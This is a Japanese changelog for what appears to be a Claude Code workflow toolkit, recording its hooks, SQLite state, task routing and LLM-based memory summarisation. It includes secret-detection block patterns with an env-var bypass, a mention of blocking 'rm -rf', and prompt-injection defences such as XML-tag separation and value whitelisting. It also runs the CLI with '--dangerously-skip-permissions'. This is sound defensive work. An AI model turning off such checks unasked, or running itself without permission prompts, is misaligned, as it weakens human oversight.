- 前回 tmp に `TASK_TYPE` があれば「前回と同じ / 別の種別」の 2 択ショートカットで質問数を最小化。なければ Skill ツールで `task-routing` を `args="from_start=true"` 付きで呼び出し。
- Step 1（開始地点選択）を **種別ごとに選択肢を絞る** 分岐に改修。feature 4 択 / bug-fix 1〜2 択（既存 plan-report 有無で動的）/ refactor 2 択 / security-audit / docs は確認のみの 1 択。
- Step 2 を **種別 × 開始地点 → フェーズ遷移** マッピング表に拡張。bug-fix → systematic-debugger 直結 / docs → doc-writer 単独 / security-audit → 並列レビュアー / refactor → wave-execution の各経路を明文化。
- `task-routing/SKILL.md` に **動作モード分岐** を追加。`args` に `from_start=true` が含まれていれば Step 1 のみ実行して `/start` に種別を返却し、Step 2〜4 はスキップ（再帰呼び出し回避）。単独利用（`/task-routing`）は Step 1〜4 すべて実行する後方互換を維持。
- `dev-workflow/SKILL.md` フェーズ A 冒頭で TASK_TYPE を読み取り、**A-1「目的選択」を削除**して A-2〜A-5 を A-1〜A-4 へ繰り上げ。これにより task-routing 5 種別との二重質問が解消。`/develop` 直接呼び出しなど Step 0.5 を経由しない場合のフォールバックも実装。
- `dev-workflow/SKILL.md` A-4（旧 A-5）の requirements-report 生成手順に `task_type:` フロントマターを追加し、後段の architect / planner / interviewer に種別を伝達。
- `init-session/SKILL.md` Step 1 で前回 TASK_TYPE を抽出して Step 3 サマリに含めるよう拡張。Step 5「ワークフローで始める」に「`/start` 内で task-routing が自動実行されるため個別呼び出し不要」と注記追加。
- `session_utils.py::create_session_template` のテンプレートに `TASK_TYPE: \n` 行を追加（SESSION 直後）。tmp 冒頭順序非依存パーサのため既存 hook（stop / restore_session / consolidate_memory）に影響なし。

### 設計判断

- **Skill ツール呼び出しのフラグ伝達は env ではなく args**: 当初 `C3_TASK_ROUTING_FROM_START=1` の env 経由を想定したが、Skill ツールは LLM 内のコンテキスト読み込みで子プロセス起動を伴わないため env が伝わらない。code-reviewer の H-1 指摘で発見し、Skill `args="from_start=true"` 方式に切り替え。
- **TASK_TYPE 値のホワイトリスト検証**: 前回 tmp から抽出した `TASK_TYPE` が `feature / bug-fix / refactor / security-audit / docs` のいずれでもない場合は `prev_type=None` として task-routing に進む（プロンプト汚染対策 [SR-V-001]）。
- **dev-workflow A-1 削除の影響緩和**: requirements-report のフロントマターに `task_type:` を必ず含めることで、後段の architect / planner / interviewer に種別を伝達。`/develop` 直接呼び出し時は dev-workflow A 冒頭で task-routing を `args="from_start=true"` 付きで呼んでフォールバック。

### 注意（既存利用先への影響）

- `/start` 起動時に Step 0.5「タスク種別の確認」が追加されるため、既存ユーザーには質問が 1 つ増える。`feature` を最初の選択肢に置き「feature を選ぶと従来の /start と同じフローに進む」と明示することで UX 劣化を最小化。
- セッション tmp の冒頭に `TASK_TYPE: \n` 行が追加される。既存 hook はこの行を順序依存でパースしないため影響なし。
- `/task-routing` 単独利用は完全な後方互換を維持。既存ユーザーの動線に影響なし。

### 内部

- 新規テスト追加: `test_session_utils.py::TestCreateSessionTemplate` に `test_contains_task_type_line` / `test_task_type_line_position_after_session` の 2 ケース。
- 全体: **747 passed / 3 skipped / 0 failed**（前回 745 + 2）。

### 関連コミット

- `b745c31` feat(skills): F-010 Phase 2 task-routing を /start に自動統合

## [1.3.0] - 2026-05-09

### マイルストーン

第 7 波として F-004（MemoryConsolidation 集約フック）の Phase 2 を A/B/C すべて完成。1.2.x までは MVP の「過去 7 日分の `## うまくいったアプローチ` / `## 試みたが失敗したアプローチ` を単純行マージして `consolidated_summary.md` に書き出すだけ」だったが、本リリースで **archive 自動整理 / 半自動 promotion 候補ログ / claude --headless による LLM 要約** の 3 機能を追加した。session ファイルの永久蓄積、見落とされがちな patterns.json の昇格候補、人間が読みづらい単純マージ、という MVP の 3 つのギャップが解消され、C3 の自己学習サイクルが完結した。

### 追加（第 7 波）

#### F-004 Phase 2-A: archive 機能で session.tmp を自動整理

- `consolidate_memory.py` に `archive_old_sessions()` を追加。21 日 (`DEFAULT_WINDOW_DAYS * 3`) 超の `YYYYMMDD.tmp` を `.claude/memory/archive/` に `shutil.move`。同名衝突時は `YYYYMMDD-{N}.tmp` で別名生成 (N=1..1000)。
- `_resolve_archive_ttl()` で env `C3_CONSOLIDATE_ARCHIVE_TTL_DAYS` を安全解決（不正値・0 以下はデフォルトに戻し、全 session 誤 archive を防止 [SR-V-001]）。
- `main()` に独立 try/except で archive ステップを追加。MVP マージ失敗と archive 失敗を分離し片方が他方を巻き込まない。
- 配布除外: `.gitignore` / `_excludes.py` / `hatch_build.py` の 3 箇所同期更新で `memory/archive/*` 追加、`memory/archive/.gitkeep` のみ残す。

#### F-004 Phase 2-B: 半自動 promotion 候補ログ

- `_load_patterns_readonly()` で `patterns.json` を読み込み専用アクセス（stop.py との書き込み競合を構造的に回避）。
- `build_promotion_candidates_section()` + `write_promotion_candidates_log()` で `promotion_candidate=true` AND NOT `promoted` のパターンを `.claude/memory/promotion-candidates.md` にアトミック書き込み（`tempfile.mkstemp` + `os.replace`）。Markdown 表 + 詳細セクションで一覧化、候補 0 件でも「候補なし」表記で前回出力を上書き。
- `_truncate_for_table()` で改行除去 + `|` / backtick エスケープ + 末尾切り詰め [SR-INJ-003]。`_extract_candidate_fields()` で表/詳細セクションの DRY 化。
- `consolidated_summary.md` 末尾にも「## 昇格候補」サマリセクションを追加。詳細は別ファイルに分離して肥大化を抑制。
- 配布除外: `promotion-candidates.md` も 3 箇所同期で除外。

#### F-004 Phase 2-C: claude --headless で LLM 要約

- `build_llm_summary_section()` で `claude -p --dangerously-skip-permissions` を subprocess 実行し、過去 7 日のセッション履歴を 5〜10 行の Markdown 箇条書きに要約。
- **プロンプトインジェクション対策** [SR-AI-001]: セッションデータを `<session_data>` / `<successful_approaches>` / `<failed_approaches>` XML タグで囲み、LLM 命令文と明確に分離。
- **再帰呼び出し抑止**: env `C3_CONSOLIDATE_LLM_DEPTH` を depth+1 で子に伝播し、>=1 で即スキップ。Stop hook → claude → Stop hook の循環を 1 サイクルで停止。timeout 60 秒で最悪ケース保護。
- **サイズ制御**: 入力 6000 文字（両セクション均等トリム）/ 出力 4000 文字（超過時は `_…（要約が長すぎたため切り詰めました）_` マーカー）。
- **フェイルセーフ多段**: claude CLI 不在 (`shutil.which` None) / TimeoutExpired / 非ゼロ returncode / 空応答 / `"Error:"` 始まり、いずれも警告ログのみで `None` を返してセクション省略。
- `write_summary()` に `enable_llm: bool = False` 引数追加（後方互換）。MVP セクション → LLM 要約 → 昇格候補サマリの順で組み立て。

### 注意（既存利用先への影響）

- `.claude/memory/archive/` ディレクトリが Stop hook 実行時に自動生成される。`.gitignore` / wheel から除外済みのため利用先プロジェクトに git 汚染は出ないが、ディスク使用量は徐々に増える（21 日超のセッション履歴を保存し続けるため）。気になる場合は `archive/` を手動削除可能。
- `.claude/memory/promotion-candidates.md` が新規生成される。同様に配布除外済み。
- claude CLI が PATH にあれば LLM 要約が走る。env `CLAUDE_BIN=/path/to/claude` で別パス指定可。CLI 不在環境（CI 等）では LLM セクションは省略され、他のセクションのみ生成される。
- `consolidated_summary.md` のフォーマットが拡張: MVP セクション後に「## LLM 要約」「## 昇格候補」が追加される（既存セクションの位置・内容は変更なし）。

### 内部

- 新規テスト追加: 17 ケース（Phase 2-A: 5 / Phase 2-B: 5 / Phase 2-C: 7）。
- 全体: **745 passed / 3 skipped / 0 failed**（前回 728 + 17）。

### 関連コミット

- `cab1650` feat(memory): F-004 Phase 2-A archive 機能で session.tmp を自動整理
- `411eee7` feat(memory): F-004 Phase 2-B 半自動 promotion 候補ログを実装
- `9ecc2da` feat(memory): F-004 Phase 2-C claude --headless で LLM 要約セクションを生成

## [1.2.0] - 2026-05-09

### マイルストーン

第 6 波として F-002（PO 集約レイヤの SQLite 化）の Phase 2 を A/B/C すべて完成。1.1.x までは「親 Claude の `runner.py` が完了後にまとめて INSERT」する Phase 1 の集約だったが、本リリースで **worktree 内の子 Claude プロセスから直接 `.claude/state/c3.db` に書き込める配管** を整備した。子 Claude が自身の進捗を能動的に報告できるようになり、PO の状態可視化（F-003）と review_decisions（F-001）／tier_outcome（F-005）の収集が worktree 内 dev-workflow からも機能するようになった。

### 追加（第 6 波）

#### F-002 Phase 2-A: 環境変数渡し + locate_c3_db env-aware 化

- `src/parallel_orchestra/c3_db.py`: `locate_c3_db()` を env-aware 化。`C3_PO_DB_PATH` 環境変数があればそれを優先し、無効なパスなら警告ログを出して既存の親方向探索に fall-through。後方互換 100%。
- 全 5 箇所の write 関数（`record_task_results` / `insert_review_decision` / `upsert_po_status` / `update_tier_params` / `record_tier_recent_outcome`）に `PRAGMA busy_timeout=5000` を冪等適用。並列書き込み増加に備える。
- `READ_ONLY_WORKTREE_ID = "(read-only)"` / `_BUSY_TIMEOUT_MS = 5000` をマジック値から定数化。
- `src/parallel_orchestra/runner.py`: `_execute_task` / `_execute_with_retry` に `po_session_id: str | None = None` 引数を追加（後方互換）。`run_manifest` の `execute_fn` から `_po_session_id` を伝搬し、subprocess 起動時の env dict に `C3_PO_DB_PATH` / `C3_PO_SESSION_ID` / `C3_PO_TASK_ID` / `C3_PO_WORKTREE_ID` の 4 変数を注入（write task / read_only 両モード対応）。
- 新規テスト: `tests/parallel_orchestra/test_po_worktree_writes.py`（5 ケース）+ `tests/parallel_orchestra/test_po_results_recording.py` に locate_c3_db env-aware の 3 ケース追加。

#### F-002 Phase 2-B: po_heartbeat CLI + subagent_log fold-in + terminal state 保護

- 新規 `.claude/hooks/po_heartbeat.py`（~98 行）: 子 Claude が任意のタイミングで状態を UPSERT できる薄い CLI。引数は `--state running|starting|completed|failed` / `--step "<text>"` / `--progress 0-100`。環境変数 `C3_PO_SESSION_ID` / `C3_PO_WORKTREE_ID` から自動取得し、欠落時はフェイルセーフで exit 0。
- `.claude/hooks/subagent_log.py`: `_maybe_upsert_po_status()` を追加。`C3_PO_WORKTREE_ID` + `C3_PO_SESSION_ID` 両方が設定されているときのみ動作し、SubagentStart で `state="running"` / SubagentStop の status を見て `"completed"` / `"failed"` を UPSERT。親 Claude セッション（環境変数なし）では完全 no-op で副作用ゼロ。`current_step` は `_MAX_CURRENT_STEP_LEN=200` 文字で切り詰め（DB 容量保護）。
- `c3_db.upsert_po_status` SQL に terminal state 保護 CASE を追加（`completed` / `failed` の行は逆行上書きを阻止、current_step / progress_pct / last_heartbeat は常に最新値で更新）。親 heartbeat と worktree 内子 heartbeat の競合で完了状態が running に逆行する事故を防ぐ。
- read 系 4 関数（`fetch_po_status` / `fetch_review_decisions` / `read_tier_params` / `read_tier_failure_rate`）にも `PRAGMA busy_timeout=5000` を追加（読み出し競合の緩和）。
- 新規テスト: `test_po_worktree_writes.py` に 8 ケース追加（PoHeartbeatCli 4 + SubagentLogPoStatusFoldIn 4）。`test_po_status_visibility.py` に terminal state 保護の 4 ケース追加。

#### F-002 Phase 2-C: ドキュメント + 動作確認

- 新規 `.claude/docs/po-worktree-writes.md`（172 行）: 環境変数仕様 / locate_c3_db 解決順 / po_heartbeat 使い方 / subagent_log 挙動 / terminal state 保護 / 並列耐性 / hook 別 worktree 内動作表 / 関連リスクをまとめた人間向けドキュメント。
- 動作確認結果: `record_review_decision.py` / `review_hint_inject.py` は env-aware locate_c3_db で worktree 内からも親リポ c3.db に書ける（追加修正不要）。`record_tier_outcome.py` は `tier_selection.json` が親 Claude セッション専用設計のため worktree 内では no-op（意図通り）。

### 注意（既存利用先への影響）

- `_execute_task` / `_execute_with_retry` のシグネチャに `po_session_id` キーワード引数が追加されたが、既存呼び出し（`po_session_id` 省略）はクラッシュしない後方互換設計。
- `upsert_po_status` の SQL 改修で terminal state（completed / failed）が保護されるようになった。これは Phase 1 までの「常に最新値で上書き」挙動からの変更点。完了状態を再 running に戻すユースケースがあれば事前に DB 行を削除する必要がある（通常そういうユースケースは想定されない）。
- 環境変数 `C3_PO_*` プレフィックスを子プロセスに注入するようになった。子から spawn された孫プロセスにも継承されるため、ネスト PO は現状非対応（孫が古い session_id を見る可能性あり）。

### 内部

- 新規テスト追加: 16 ケース（Phase 2-A: 8、Phase 2-B: 8、Phase 2-C: 0）。
- 全体: 725 passed / 3 skipped / 0 failed。

### 関連コミット

- `1ea6b7f` feat(po): F-002 Phase 2-A worktree 内からの直接 SQLite 書き込み配管
- `c37e576` feat(po): F-002 Phase 2-B worktree 内 heartbeat 入口
- `8287894` docs(po): F-002 Phase 2-C ドキュメント追加

## [1.1.1] - 2026-05-09

### 修正

- v1.1.0 の wheel に開発元リポジトリの `.claude/state/tier_selection.json`（hooks が実行時に書き出す一時ファイル）が混入していた問題を修正。`c3 update` 実行時に利用先プロジェクトに「開発元の最後の Tier 選択結果」がコピーされてしまっていた。
- 恒久対策として `src/c3/_excludes.py` / `hatch_build.py` の `EXCLUDE_PATTERNS` を `state/c3.db*` から `state/*`（`KEEP_PATTERNS` の `state/.gitkeep` のみ残す）に変更。今後 `state/` 配下に新規ファイルが増えても自動的に配布除外される。
- `.gitignore` も同様に `.claude/state/c3.db*` 3 行から `.claude/state/*` + `!.claude/state/.gitkeep` に変更。

### 内部

- `.claude/settings.json` の permission allow 一覧に `git tag*` / `git push origin main` / `git push origin v*` / `gh release create v*` / `gh release view v*` を追加（リリース作業の自動化）。

### 既存利用先への対応

- v1.1.0 を `c3 update` で導入済みの場合、`.claude/state/tier_selection.json` が残っている可能性がある。次回プロンプトで上書きされるか、`record_tier_outcome.py` 実行時に削除されるため副作用は無いが、気になる場合は手動で削除可。

## [1.1.0] - 2026-05-09

### マイルストーン

第 5 波として F-005（Tier 自動ルーティング）の Phase 2 を A/B/C すべて完成。1.0.0 までは「推奨 Tier を `additionalContext` で提示するだけ」の MVP だったが、本リリースで PO 経由のサブエージェントについては **起動時の model を Tier 推奨で動的上書き** するレコメンダーから自動オペレーターへ進化した。さらに過去類似タスクからの complexity 補正と、Haiku 連続失敗時の自動エスカレーションを追加し、F-005 全体の精度・コスト最適化が機能するようになった。

### 追加（第 5 波）

#### F-005 Phase 2-A: model 動的切替（PO 経由）

- `src/parallel_orchestra/manifest.py`: `Task` dataclass に `model_override: str | None`、`Defaults` に `model: str | None` を追加。許可値は `haiku`/`sonnet`/`opus`。`_KNOWN_TASK_KEYS` / `_KNOWN_DEFAULTS_KEYS` に `model` を許可。
- `src/parallel_orchestra/runner.py`: `_resolve_effective_model()` / `_read_tier_selection()` を新規追加。優先順位は (1) `tier_selection.json` の `suggested_model` → (2) `Task.model_override` → (3) `Defaults.model` → (4) frontmatter。値がある場合は `claude --agents '{"<agent>":{"model":"<tier>"}}'` で起動、無ければ既存の `--agent <name>` で後方互換。
- `.claude/hooks/select_tier.py`: `tier_selection.json` payload に `suggested_model` フィールドを追加（tier 名と model 短縮名は同一）。
- 新規テスト: `tests/parallel_orchestra/test_runner_model_override.py`（14 ケース、優先順位 4 パターン + フォールバック含む）。
- スコープ: PO 経由のサブエージェントのみ。親 Claude の Agent ツール経由は公式 API に動的 model 指定手段が無く対象外（CHANGELOG / dev-workflow.md で明示）。

#### F-005 Phase 2-B: Haiku 失敗フォールバック（次回補正のみ）

- `.claude/hooks/schema.sql` に `tier_recent_outcomes` テーブルを新規追加（直近 outcome を保持）。`SCHEMA_VERSION` を 1 → 2 に bump。
- `src/parallel_orchestra/c3_db.py` に `record_tier_recent_outcome()` / `read_tier_failure_rate()` を追加。直近 N 件（既定 10、最小サンプル数 5）から failure rate を計算。
- `.claude/hooks/select_tier.py` に `maybe_escalate()` を実装。Beta サンプリング後、failure rate ≥ 0.5 で 1 段昇格（haiku → sonnet, sonnet → opus）。opus は最上位なので昇格なし。`tier_selection.json` に `escalated: true` / `escalation_reason` を残す。
- `.claude/hooks/record_tier_outcome.py`: tier_bandit 更新と並行して `tier_recent_outcomes` にも 1 件追記。
- 新規テスト: `tests/hooks/test_select_tier_escalation.py`（10 ケース、境界値・サンプル不足・opus 抑止を含む）。
- 設計判断: 同一プロンプト retry はせず「次回プロンプトの選択補正」のみ。倍コストと PO retry 機構との二重化を避けるため案 A を採用。

#### F-005 Phase 2-C: 類似度推定（complexity 推定の精度向上）

- 新規 `.claude/logs/prompt-history.jsonl`（実行時生成、`.gitignore` / `EXCLUDE_PATTERNS` で配布除外済み）。
- `.claude/hooks/select_tier.py`: `difflib.SequenceMatcher` で過去プロンプトとの類似度を計算。threshold 0.8 以上で complexity を上書き、0.6-0.8 は信頼度補強のみ。`tier_selection.json` に prompt 情報（prefix 200 文字 + SHA256 先頭 16 文字）を含める。末尾 1000 行のみ `collections.deque` で読み込み（O(n) のスキャンを抑制）。
- `.claude/hooks/record_tier_outcome.py`: tier_selection.json から prompt 情報を読み、`prompt-history.jsonl` に 1 行追記。旧フォーマット（prompt 情報なし）はスキップする後方互換。
- 新規テスト: `tests/hooks/test_similarity_boost.py`（14 ケース）+ `tests/hooks/test_record_tier_outcome.py` に 4 ケース追加。
- プライバシー対策: prefix 200 文字 + SHA256 16 文字のみ保存し、フルプロンプトは保存しない。

### 注意（既存利用先への影響）

- PO の動的 model 切替は **PO 経由のサブエージェントのみ** 対象。dev-workflow フェーズ A/B/C/E や対話中の Agent ツール経由は依然 frontmatter 指定が優先される。コスト最適化したい場合は手動切替が必要。
- `.claude/state/c3.db` は `SCHEMA_VERSION` 2 に bump されるが、`CREATE TABLE IF NOT EXISTS` のみで既存 DB を破壊しない（マイグレーション不要）。
- `.claude/logs/prompt-history.jsonl` は新規生成される。`.gitignore` / `EXCLUDE_PATTERNS` で除外済みのため利用先プロジェクトに git 汚染は出ない。

### 内部

- 新規テスト追加: 14（Phase 2-A）+ 10（Phase 2-B）+ 14 + 4（Phase 2-C）= **42 ケース**。
- 全体テスト: **705 passed / 3 skipped / 0 failed**（前バージョン 663 → 705、+42）。

## [1.0.0] - 2026-05-09

### マイルストーン

c3 追加予定機能リスト（10 機能 F-001 〜 F-010）を全て実装完了。第 1 波（F-006/007/008）→ 第 2 波（F-009 基盤）→ 第 3 波（F-001/002/004/010）→ 第 4 波（F-003/005）の段階的リリースが完了し、Ruflo 調査から派生した「自己観測 + 自己学習」C3 が 1.0 として一区切り。

### 追加（第 4 波）

#### F-003: PO 並列処理の状況可視化

- `src/parallel_orchestra/c3_db.py` に `upsert_po_status()` / `fetch_po_status()` を追加（SQLite 3.24+ の `INSERT ... ON CONFLICT ... DO UPDATE` で UPSERT、未知 state は警告のみで通過）。
- `src/parallel_orchestra/runner.py` の `_Dashboard` に `snapshot_states()`（thread-safe コピー）を追加。`_PO_STATUS_STATE_MAPPING` で内部 `_TaskStatus` → schema state の語彙変換を定義。新規 `_heartbeat_po_status_loop()` 関数で 30 秒ごとに状態を UPSERT（waiting タスクは除外）。
- `run_manifest()` で session_id を上部に移動（F-002 と F-003 で共有）、dashboard が enabled な場合のみ heartbeat スレッドを起動。`dashboard.stop()` の前に最終状態を 1 回 UPSERT してからスレッド停止。
- 新規 `.claude/skills/po-status/SKILL.md`（4 種の SELECT パターン: 直近 active / session 別 / stale 検出 / 全履歴）。
- `tests/parallel_orchestra/test_po_status_visibility.py` 新規追加（19 ケース）。

#### F-005: Tier 自動ルーティング（MVP）

- `src/parallel_orchestra/c3_db.py` に `read_tier_params()` / `update_tier_params()` を追加。各 Tier の Beta(α, β) を行が無ければ `Beta(1,1)` で初期化扱い、UPSERT で α または β を加算、trials+=1。
- 新規 `.claude/hooks/select_tier.py`（UserPromptSubmit hook）: 複雑度を文字数 + キーワードで simple/medium/complex に推定。合計 trials < 30 は uniform random（学習データ収集期）、≥ 30 は `random.betavariate()` による純 Thompson Sampling で Tier 選定。結果を `.claude/state/tier_selection.json` に保存し、`additionalContext` で「推奨 Tier: sonnet（信頼度 trials=12）」を返す。
- 新規 `.claude/hooks/record_tier_outcome.py`（CLI）: dev-workflow から `--outcome success/failure` で呼ばれて α/β を更新、json を削除（DB 不在時は json 維持してリトライ可能）。
- `.claude/settings.json` の `UserPromptSubmit` セクションを新規追加し `select_tier.py` を登録。
- `.claude/skills/dev-workflow/SKILL.md` フェーズ E-2（最終承認）のみに `record_tier_outcome.py` 呼び出しを統合（多重カウント防止のため E-1 では呼ばない）。
- 新規テスト 30 ケース（`test_select_tier.py` 24 ケース + `test_record_tier_outcome.py` 6 ケース）。
- 依存ライブラリ追加なし（`random.betavariate()` で stdlib 完結）。
- **MVP スコープ**: 推奨提示のみ（agent の `model:` フロントマター動的書き換えは次フェーズ）。

### MVP として残した拡張ポイント

- F-002 Phase 2: PO の worktree 内からの直接 SQLite 書き込み（環境変数で DB パス共有）。
- F-004: patterns.json の自動 promotion 判定変更、auto-memory への直接書き込み、LLM 要約による集約。
- F-005: agent の `model:` フロントマター動的書き換え、Haiku 失敗時の Sonnet 自動昇格、過去類似タスクからの complexity 類推。

### 注意（既存利用先への影響）

- `UserPromptSubmit` hook が新規登録される。プロンプト送信時に毎回 `additionalContext` で推奨 Tier が表示されるようになる。
- `Stop` hook は既に F-004 で追加された `consolidate_memory.py` がいる。第 4 波で Stop 周りの追加変更はない。
- レビューフロー（dev-workflow フェーズ E-2）の最終承認時に `record_tier_outcome.py` が呼ばれて c3.db に記録される。記録失敗時は `tier_selection.json` が残るが、次回プロンプトで上書きされるため副作用なし。

### 内部

- 新規テスト追加: 19（F-003）+ 30（F-005）= **49 ケース**。
- 全体テスト: **663 passed / 3 skipped / 0 failed**（前バージョン 614 → 663、+49）。

## [0.9.1] - 2026-05-09

### 修正

- F-004 で生成される `.claude/memory/consolidated_summary.md` が `.gitignore` および `EXCLUDE_PATTERNS` に登録されていなかったため、利用先プロジェクトで余計な untracked ファイルが残ってしまう問題を修正。`.gitignore` / `src/c3/_excludes.py` / `hatch_build.py` の 3 箇所に追加。

## [0.9.0] - 2026-05-09

### 追加（第 2 波・第 3 波）

#### F-009: DuckDB ハイブリッド構成（基盤）
- `pyproject.toml` の `dependencies` に `duckdb>=0.10` を追加（必須化）。
- 新規 `.claude/hooks/schema.sql`: 6 テーブル（`schema_version` / `review_decisions` / `po_results` / `po_status` / `tier_bandit` / `agent_runs`）の DDL を定義。
- 新規 `.claude/hooks/init_c3_db.py`: `.claude/state/c3.db` を WAL モードで初期化し、`CREATE TABLE IF NOT EXISTS` で冪等にスキーマ適用。失敗してもセッションを止めない。
- `.claude/settings.json` の `SessionStart` に登録（matcher 空で全セッション開始時に実行）。
- 配布版にも `.claude/state/.gitkeep` でディレクトリ確保。`c3.db` 本体は `.gitignore` / `EXCLUDE_PATTERNS` で除外。
- 書き込みは Python 標準 `sqlite3`、読み・分析は DuckDB の `sqlite_scanner` で ATTACH するハイブリッド構成。

#### F-010: タスク種別 → エージェント編成 skill
- 新規 `.claude/skills/task-routing/SKILL.md`: bug-fix / feature / refactor / security-audit / docs の 5 種別 × 対応エージェント編成テーブルを定義。
- AskUserQuestion での選択 → 編成提示 → 承認 → 起動の 4 Step フロー。新エージェント追加時は本 SKILL.md の編成テーブルも更新する旨を注記。

#### F-002: PO 集約レイヤ SQLite 化（Phase 1）
- 新規 `src/parallel_orchestra/c3_db.py`: `locate_c3_db()` / `record_task_results()` で TaskResult を `po_results` テーブルに INSERT。DB 不在時 / SQL エラー時は警告ログのみで PO 本体を止めない。
- `src/parallel_orchestra/runner.py`: `run_manifest()` 終了時に `record_task_results` を呼ぶ。`session_id` は `{manifest.name}_{started_at}` 形式で自動生成。
- Phase 2（worktree 内からの直接書き込み）は要望が出るまで保留。

#### F-001: レビュー判断ヒント機能
- `.claude/rules/code-review-checklist.md` / `security-review-checklist.md` の全項目（CR: 58 / SR: 47）に `[CR-XX-NNN]` / `[SR-XX-NNN]` 形式の ID を付与。
- `.claude/agents/code-reviewer.md` / `security-reviewer.md` の Workflow に「指摘時に該当 ID を併記」の指示を追加。
- `src/parallel_orchestra/c3_db.py` に `fetch_review_decisions` / `insert_review_decision` / `aggregate_decisions` ヘルパーを追加。
- 新規 `.claude/hooks/review_hint_inject.py`: レビューレポートから ID を抽出し、`c3.db.review_decisions` の過去判断を「## 過去判断ヒント」として末尾に追記。6 ヶ月超は `[要再評価]` ラベル、両レポートで同一 ID は ⚠ 重複指摘フラグを付与。
- 新規 `.claude/hooks/record_review_decision.py`: dev-workflow から判断を `c3.db` に INSERT する CLI ラッパー。
- `.claude/skills/dev-workflow/SKILL.md` フェーズ E に上記スクリプトの呼び出しを統合。

#### F-004: MemoryConsolidation 集約フック（MVP）
- `.claude/hooks/session_utils.py` に `extract_section()` を共通化（既存 `restore_session.py` の独自実装は後方互換のため残置）。
- 新規 `.claude/hooks/consolidate_memory.py`: 過去 7 日分の `.claude/memory/sessions/*.tmp` から「うまくいったアプローチ」「試みたが失敗したアプローチ」を抽出し、重複行除去 + 出現順保持で `.claude/memory/consolidated_summary.md` に出力。LLM 要約は使わず決定論的な単純行マージ。
- `.claude/settings.json` の `Stop` hook 配列に登録（既存 `stop.py` と並列実行）。
- patterns.json の自動 promotion 判定変更や auto-memory への直接書き込みは次フェーズで検討。

### 内部（テスト・運用ドキュメント）

- 新規テストファイル 4 件 / 計 47 ケース追加:
  - `tests/hooks/test_init_c3_db.py`（9 ケース）
  - `tests/parallel_orchestra/test_po_results_recording.py`（12 ケース）
  - `tests/hooks/test_review_hint_inject.py`(16 ケース）
  - `tests/hooks/test_consolidate_memory.py`（10 ケース）
- 全体テスト: **614 passed / 3 skipped / 0 failed**（前バージョン 567 → 614、+47）。
- 機能検討ドキュメント 4 件（`ruflo_research_result.md` / `c3候補機能への質問に対する回答.md` / `c3候補機能採用.md` / `c3追加予定機能リスト.md`）はローカル管理のみ（git / 配布物から除外）。

### 注意（既存利用先への影響）

- `pyproject.toml` の依存に DuckDB が追加された。`pip install --upgrade claude-code-conductor` で自動的に取り込まれる。Python 3.10 以上で動作する軽量パッケージ（wheel 10-30MB）。
- `SessionStart` 時に `.claude/state/c3.db` が自動生成される（無ければ作成、既存なら no-op）。利用先プロジェクトでは `.gitignore` に `.claude/state/c3.db*` を追加することを推奨。
- レビュー時の `code-reviewer` / `security-reviewer` の出力に `[CR-XX-NNN]` / `[SR-XX-NNN]` 形式の ID 表記が含まれるようになる。
- `Stop` 時に `.claude/memory/consolidated_summary.md` が自動更新される。

## [0.8.0] - 2026-05-08

### 追加（フック・第 1 波）

- **F-006: Bash 秘密情報検出フック**: `hooks/pre_tool.py` に正規表現ベースの判定を追加。`password=` / `api_key=` / `Bearer` / `token=` / `secret=` / `aws_secret_access_key=` / PEM 秘密鍵の 7 パターンを検出してブロックする。誤爆時は環境変数 `C3_SKIP_SECRET_CHECK=1` で bypass 可能。警告メッセージには検出値そのものを含めず、二次漏洩を防ぐ設計。これは既存 `security-review-checklist.md` の項目「秘密情報がログに出力されていないか」を実行前に自動化するもの。
- **F-007: Edit 後コード品質スキャンフック**: 新規 `hooks/post_tool.py` を追加し、Write / Edit 完了後にコード品質スキャンを実行する。`console.log` / `print(` / `TODO` / `FIXME` / `XXX` を検出して警告（**非ブロッキング**、`exit 0`）。対象拡張子は `.py` / `.js` / `.ts` / `.tsx` / `.jsx` / `.cs` / `.go` / `.rs`。バイナリ（先頭 8 KB に NUL バイトを含む）と 256 KB 超は先頭のみスキャン。`settings.json` の `PostToolUse` に既存 `validate_skill_change.py` と並列で登録。配布版にも含める。
- **F-008: SubagentStop メトリクス拡張**: `hooks/subagent_log.py` の `_SAFE_PAYLOAD_FIELDS` に `total_tokens` / `status` / `token_usage` / `model` を追加。Tier 自動ルーティング（学習ベースのモデル選択）の学習データ収集の前提となる。`result` 系は応答本文・コード断片の混入リスクがあるため引き続き除外。

### 注意（既存利用先への影響）

- F-006 は既存 Bash 実行に対して **新規ブロック動作** を導入する。`echo password=...` のような書式は今後ブロックされるため、誤爆した場合は `C3_SKIP_SECRET_CHECK=1` を設定して回避すること。
- F-007 は警告のみで非ブロッキング。既存 `validate_skill_change.py` と並列実行されるため、`.claude/skills/` 配下のファイル変更時は両方の hook が動く（出力重複は許容、責務分離優先）。

### 内部（テスト・除外設定）

- `tests/hooks/test_pre_tool.py` を新規追加（14 ケース）。既存 `rm -rf` 等のリグレッション防止 + F-006 各種検出 / 偽陽性回避 / bypass 動作を網羅。
- `tests/hooks/test_post_tool.py` を新規追加（15 ケース）。各パターン検出 / 対象外拡張子スキップ / バイナリスキップ / 大ファイル制限 / 言語制限を網羅。
- `tests/hooks/test_subagent_log.py` に `TestF008MetricsFieldsExtended` クラス（4 ケース）を追加。新フィールド記録 / `result` 除外維持 / 並列ペアリングの整合を検証。
- 全体テスト: **567 passed / 3 skipped / 0 failed**（既存 534 + 新規 33）。
- 機能検討ドキュメント 4 件（`ruflo_research_result.md` / `c3候補機能への質問に対する回答.md` / `c3候補機能採用.md` / `c3追加予定機能リスト.md`）を `.gitignore` と `EXCLUDE_PATTERNS`（`src/c3/_excludes.py` と `hatch_build.py` の両方）に追加し、git 追跡と wheel 配布の両方から除外。

## [0.7.1] - 2026-05-08

### 追加（開発者向け）

- `agents/`: developer / tester / code-reviewer / security-reviewer / systematic-debugger の 5 サブエージェントに `memory: project` フロントマターを付与。`.claude/agent-memory/<エージェント名>/MEMORY.md` が起動時にシステムプロンプトへ自動注入され、セッションをまたいだ知見蓄積が可能になった。配布版（`_template/`）には `agent-memory/` を含めず、利用側はゼロから蓄積する方針。
- `hooks/subagent_log.py`（C3 開発版専用）: SubagentStart / SubagentStop イベントの payload を `.claude/logs/agent-runs.jsonl` に追記する hook を追加。`payload.agent_id` ベースで Start / Stop をペアリングし `duration_seconds` を計算。配布版（`_template/`）からは `EXCLUDE_PATTERNS` で除外。

### 修正（`subagent_log.py` 堅牢化）

- U+2028 / U+2029 を JSON ASCII エスケープして JSONL 構造破壊を防止。
- payload をホワイトリスト方式でサニタイズし、`last_assistant_message` 等の長文・任意コンテンツが永続化されないように変更。
